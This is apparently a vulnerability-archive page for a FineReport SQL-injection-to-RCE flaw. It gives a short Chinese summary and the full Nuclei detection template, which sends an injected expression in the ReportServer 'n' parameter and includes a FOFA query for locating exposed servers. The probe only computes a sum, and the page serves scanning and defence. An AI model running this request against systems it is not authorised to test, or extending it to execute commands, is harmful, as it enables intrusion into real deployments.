---
title: 'finereport-sqli-rce: FineReport SQLi - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: 帆软
product: 帆软FineReport报表
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/finereport/finereport-sqli-rce.yaml
biupoc_url: https://poc.biu.life/ti/wADxv_BqAwuho_jggExEEZsaCR5EJDdfl5hwQ2mf2KNDktkTJ8TaIVKW80jhto1Vg6KPDcgAOvQNE7Vf_xj_FXoKQFU2S6tpanI3SJW_SA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/finereport/finereport-sqli-rce.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.0
- https://github.com/hanc00l/poc_map
- https://www.cvedetails.com/cve/CVE-2024-33450/
- https://cve.imfht.com/detail/CVE-2024-33450?lang=en
- https://blog.csdn.net/weixin_28363123/article/details/158669383
- https://help.fanruan.com/finereport-en/doc-view-3679.html
---

# finereport-sqli-rce: FineReport SQLi - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wADxv_BqAwuho_jggExEEZsaCR5EJDdfl5hwQ2mf2KNDktkTJ8TaIVKW80jhto1Vg6KPDcgAOvQNE7Vf_xj_FXoKQFU2S6tpanI3SJW_SA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：帆软FineReport报表
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Access URL:/webroot/decision/view/ReportServer?test=&n=, which can execute the SQL statement in GET parameter n. This vulnerability is caused by Fanruan's own sqlite-jdbc-x.x.x.x.jar driver.

## PoC

```yaml
id: finereport-sqli-rce

info:
  name: FineReport SQLi - Remote Code Execution
  author: adeljck
  severity: critical
  description: |
    Access URL:/webroot/decision/view/ReportServer?test=&n=, which can execute the SQL statement in GET parameter n. This vulnerability is caused by Fanruan's own sqlite-jdbc-x.x.x.x.jar driver.
  reference:
    - https://github.com/wy876/POC/blob/main/%E5%B8%86%E8%BD%AF%E7%B3%BB%E7%BB%9FReportServer%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%AF%BC%E8%87%B4RCE.md
  metadata:
    max-request: 1
    verified: true
    fofa-query: app="帆软-FineReport"
  tags: finereport,rce,sqli,vuln

variables:
  string: '{{rand_base(8, "abc")}}'

http:
  - raw:
      - |
        GET /webroot/decision/view/ReportServer?{{string}}=&n=${sum(1024,123)} HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

    matchers-condition: and
    matchers:
      - type: word
        part: location
        words:
          - 'report?{{string}}&n=1147'

      - type: status
        status:
          - 200
          - 302
# digest: 4a0a00473045022013dbf8f79338275175048d93ef7f04ec0241a28db29709b5f1aa241375632fb60221009edd8dd21a336cf7ae3d7a45ca7acbb502f924090cd53c8b28e32c9c105d12e6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_finereport-sqli-rce-finereport-sqli-remote-code-execution.yaml`](../../pocs/2025/2025_finereport-sqli-rce-finereport-sqli-remote-code-execution.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/finereport/finereport-sqli-rce.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.0
- https://github.com/hanc00l/poc_map
- https://www.cvedetails.com/cve/CVE-2024-33450/
- https://cve.imfht.com/detail/CVE-2024-33450?lang=en
- https://blog.csdn.net/weixin_28363123/article/details/158669383
- https://help.fanruan.com/finereport-en/doc-view-3679.html
